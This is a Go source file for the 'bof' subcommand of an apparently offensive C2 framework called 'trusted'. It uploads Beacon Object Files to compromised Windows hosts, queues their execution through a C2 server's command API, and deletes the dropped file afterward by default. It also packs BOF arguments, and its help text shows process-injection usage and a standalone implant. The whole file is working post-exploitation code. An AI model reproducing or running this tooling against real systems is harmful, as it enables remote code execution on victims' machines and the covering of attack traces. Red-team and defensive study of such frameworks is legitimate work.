package main

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"strings"

	"github.com/spf13/cobra"
)

var bofCmd = &cobra.Command{
	Use:   "bof",
	Short: "BOF (Beacon Object File) loader — execute COFF .o files via C2 agents or directly",
	Long: `Beacon Object File (BOF) management and remote execution.

A BOF is a COFF object file (.o) compiled for Windows with a "go" entry point.
Trusted can deliver and execute BOFs to C2-connected agents, or you can run
bofloader.exe directly on a target (standalone Windows implant).

Subcommands:
  run     - Deliver and execute a BOF via a connected C2 session
  list    - List available BOFs in a directory
  pack    - Pack arguments for a BOF (print as hex for use with bofloader.exe)

BOF argument types: str:<val>  wstr:<val>  int:<val>  short:<val>  bin:<hex>

Examples:
  trusted bof run -s <session-id> -f ./whoami.o --c2 http://localhost:8080
  trusted bof run -s <session-id> -f ./inject.o --args "str:target.exe int:1234"
  trusted bof pack "str:hello wstr:world int:42"
  bofloader.exe -bof whoami.o                          # run directly on target`,
}

var bofRunCmd = &cobra.Command{
	Use:   "run",
	Short: "Deliver and execute a BOF via a connected C2 agent",
	RunE: func(cmd *cobra.Command, args []string) error {
		c2URL, _ := cmd.Flags().GetString("c2")
		sessionID, _ := cmd.Flags().GetString("session")
		bofFile, _ := cmd.Flags().GetString("file")
		argsStr, _ := cmd.Flags().GetString("args")
		entry, _ := cmd.Flags().GetString("entry")
		deleteAfter, _ := cmd.Flags().GetBool("delete-after")

		if c2URL == "" {
			return fmt.Errorf("--c2 <url> required")
		}
		if sessionID == "" {
			return fmt.Errorf("--session <id> required")
		}
		if bofFile == "" {
			return fmt.Errorf("--file <bof.o> required")
		}

		bofData, err := os.ReadFile(bofFile)
		if err != nil {
			return fmt.Errorf("read BOF: %w", err)
		}

		// The C2 agent will receive the BOF via the deploy mechanism and execute bofloader.exe.
		// Build the command: bofloader.exe -bof <remote_path> [-args "..."] [-entry <name>]
		remotePath := `C:\Windows\Temp\bof_tmp.o`
		bofloaderPath := `C:\Windows\Temp\bofloader.exe`

		bofloaderCmd := fmt.Sprintf(`%s -bof "%s"`, bofloaderPath, remotePath)
		if argsStr != "" {
			bofloaderCmd += fmt.Sprintf(` -args %q`, argsStr)
		}
		if entry != "" && entry != "go" {
			bofloaderCmd += fmt.Sprintf(` -entry "%s"`, entry)
		}

		fmt.Printf("[*] BOF run: delivering %s (%d bytes) to session %s\n", bofFile, len(bofData), sessionID)
		fmt.Printf("[*] C2:     %s\n", c2URL)
		fmt.Printf("[*] Exec:   %s\n", bofloaderCmd)

		fmt.Printf("[*] Uploading BOF to %s ...\n", remotePath)
		if err := runDeploy(c2URL, sessionID, bofFile, remotePath, false); err != nil {
			return fmt.Errorf("deploy BOF file: %w", err)
		}

		cmdID, err := queueC2Command(c2URL, sessionID, bofloaderCmd)
		if err != nil {
			return fmt.Errorf("queue BOF command: %w", err)
		}
		fmt.Printf("[+] BOF command queued (ID: %s)\n", cmdID)

		if deleteAfter {
			delCmd := fmt.Sprintf(`cmd.exe /c del /f /q "%s"`, remotePath)
			delID, delErr := queueC2Command(c2URL, sessionID, delCmd)
			if delErr != nil {
				fmt.Printf("[!] Could not queue cleanup command: %v\n", delErr)
			} else {
				fmt.Printf("[*] Cleanup queued (ID: %s) — will delete %s after BOF execution\n", delID, remotePath)
			}
		}

		fmt.Println("[+] BOF delivered and execution queued. Use 'trusted c2 console' or GET /api/results to collect output.")
		return nil
	},
}

// queueC2Command POSTs to /api/command and returns the assigned command ID.
func queueC2Command(c2URL, sessionID, command string) (string, error) {
	body, err := json.Marshal(map[string]string{
		"session_id": sessionID,
		"command":    command,
	})
	if err != nil {
		return "", fmt.Errorf("marshal command: %w", err)
	}

	resp, err := http.Post(c2URL+"/api/command", "application/json", bytes.NewReader(body))
	if err != nil {
		return "", fmt.Errorf("POST /api/command: %w", err)
	}
	defer resp.Body.Close()

	respBody, err := io.ReadAll(resp.Body)
	if err != nil {
		return "", fmt.Errorf("read response: %w", err)
	}

	if resp.StatusCode != http.StatusOK {
		return "", fmt.Errorf("C2 returned %d: %s", resp.StatusCode, string(respBody))
	}

	var result map[string]interface{}
	if err := json.Unmarshal(respBody, &result); err != nil {
		return "", fmt.Errorf("parse response: %w", err)
	}

	cmdID, _ := result["command_id"].(string)
	if cmdID == "" {
		return "", fmt.Errorf("no command_id in response: %s", string(respBody))
	}
	return cmdID, nil
}

var bofPackCmd = &cobra.Command{
	Use:   "pack <args>",
	Short: "Pack BOF arguments and print as hex (for use with bofloader.exe -args)",
	Args:  cobra.ExactArgs(1),
	RunE: func(cmd *cobra.Command, args []string) error {
		packed, err := packBOFArgs(args[0])
		if err != nil {
			return err
		}
		if len(packed) == 0 {
			fmt.Println("(empty args)")
			return nil
		}
		fmt.Printf("Hex: %s\n", toHex(packed))
		fmt.Printf("Len: %d bytes\n", len(packed))
		return nil
	},
}

var bofListCmd = &cobra.Command{
	Use:   "list [directory]",
	Short: "List .o BOF files in a directory",
	RunE: func(cmd *cobra.Command, args []string) error {
		dir := "."
		if len(args) > 0 {
			dir = args[0]
		}
		entries, err := os.ReadDir(dir)
		if err != nil {
			return fmt.Errorf("read dir: %w", err)
		}
		fmt.Printf("BOF files in %s:\n", dir)
		for _, e := range entries {
			if !e.IsDir() && strings.HasSuffix(e.Name(), ".o") {
				info, _ := e.Info()
				fmt.Printf("  %-40s  %d bytes\n", e.Name(), info.Size())
			}
		}
		return nil
	},
}

func init() {
	rootCmd.AddCommand(bofCmd)
	bofCmd.AddCommand(bofRunCmd, bofPackCmd, bofListCmd)

	bofRunCmd.Flags().String("c2", "", "C2 server URL (e.g. http://localhost:8080)")
	bofRunCmd.Flags().StringP("session", "s", "", "C2 session ID")
	bofRunCmd.Flags().StringP("file", "f", "", "Local BOF (.o) file")
	bofRunCmd.Flags().String("args", "", "BOF arguments: type:value pairs (str:x int:42 ...)")
	bofRunCmd.Flags().String("entry", "go", "BOF entry point symbol (default: go)")
	bofRunCmd.Flags().Bool("delete-after", true, "Delete BOF from target after execution")
}

// packBOFArgs is a re-export of the argument packing logic for the CLI (same as bofloader/main.go).
func packBOFArgs(s string) ([]byte, error) {
	if s == "" {
		return nil, nil
	}
	var payload []byte
	parts := strings.Fields(s)
	for _, part := range parts {
		colon := strings.IndexByte(part, ':')
		if colon < 0 {
			return nil, fmt.Errorf("invalid arg %q: expected type:value", part)
		}
		typ := strings.ToLower(part[:colon])
		val := part[colon+1:]

		switch typ {
		case "str":
			data := append([]byte(val), 0)
			payload = bofAppendArg(payload, 0, data)
		case "wstr":
			runes := []rune(val)
			wdata := make([]byte, (len(runes)+1)*2)
			for i, r := range runes {
				wdata[i*2] = byte(r)
				wdata[i*2+1] = byte(r >> 8)
			}
			payload = bofAppendArg(payload, 1, wdata)
		case "int":
			var v int32
			fmt.Sscanf(val, "%d", &v)
			data := []byte{byte(v), byte(v >> 8), byte(v >> 16), byte(v >> 24)}
			payload = bofAppendArg(payload, 2, data)
		case "short":
			var v int16
			fmt.Sscanf(val, "%d", &v)
			data := []byte{byte(v), byte(v >> 8)}
			payload = bofAppendArg(payload, 3, data)
		case "bin", "hex":
			data, err := hexDecodeStr(val)
			if err != nil {
				return nil, fmt.Errorf("invalid hex %q: %w", val, err)
			}
			payload = bofAppendArg(payload, 4, data)
		default:
			return nil, fmt.Errorf("unknown type %q", typ)
		}
	}
	buf := make([]byte, 4+len(payload))
	buf[0] = byte(len(payload))
	buf[1] = byte(len(payload) >> 8)
	buf[2] = byte(len(payload) >> 16)
	buf[3] = byte(len(payload) >> 24)
	copy(buf[4:], payload)
	return buf, nil
}

func bofAppendArg(buf []byte, typ uint16, data []byte) []byte {
	hdr := make([]byte, 6)
	hdr[0] = byte(typ); hdr[1] = byte(typ >> 8)
	hdr[2] = byte(len(data)); hdr[3] = byte(len(data) >> 8)
	hdr[4] = byte(len(data) >> 16); hdr[5] = byte(len(data) >> 24)
	return append(append(buf, hdr...), data...)
}

func hexDecodeStr(s string) ([]byte, error) {
	if len(s)%2 != 0 {
		return nil, fmt.Errorf("odd hex length")
	}
	out := make([]byte, len(s)/2)
	for i := 0; i < len(s); i += 2 {
		hi := hexNib(s[i])
		lo := hexNib(s[i+1])
		if hi < 0 || lo < 0 {
			return nil, fmt.Errorf("invalid hex at %d", i)
		}
		out[i/2] = byte(hi<<4 | lo)
	}
	return out, nil
}

func hexNib(c byte) int {
	switch {
	case c >= '0' && c <= '9':
		return int(c - '0')
	case c >= 'a' && c <= 'f':
		return int(c-'a') + 10
	case c >= 'A' && c <= 'F':
		return int(c-'A') + 10
	}
	return -1
}

func toHex(b []byte) string {
	const hex = "0123456789abcdef"
	out := make([]byte, len(b)*2)
	for i, v := range b {
		out[i*2] = hex[v>>4]
		out[i*2+1] = hex[v&0xf]
	}
	return string(out)
}
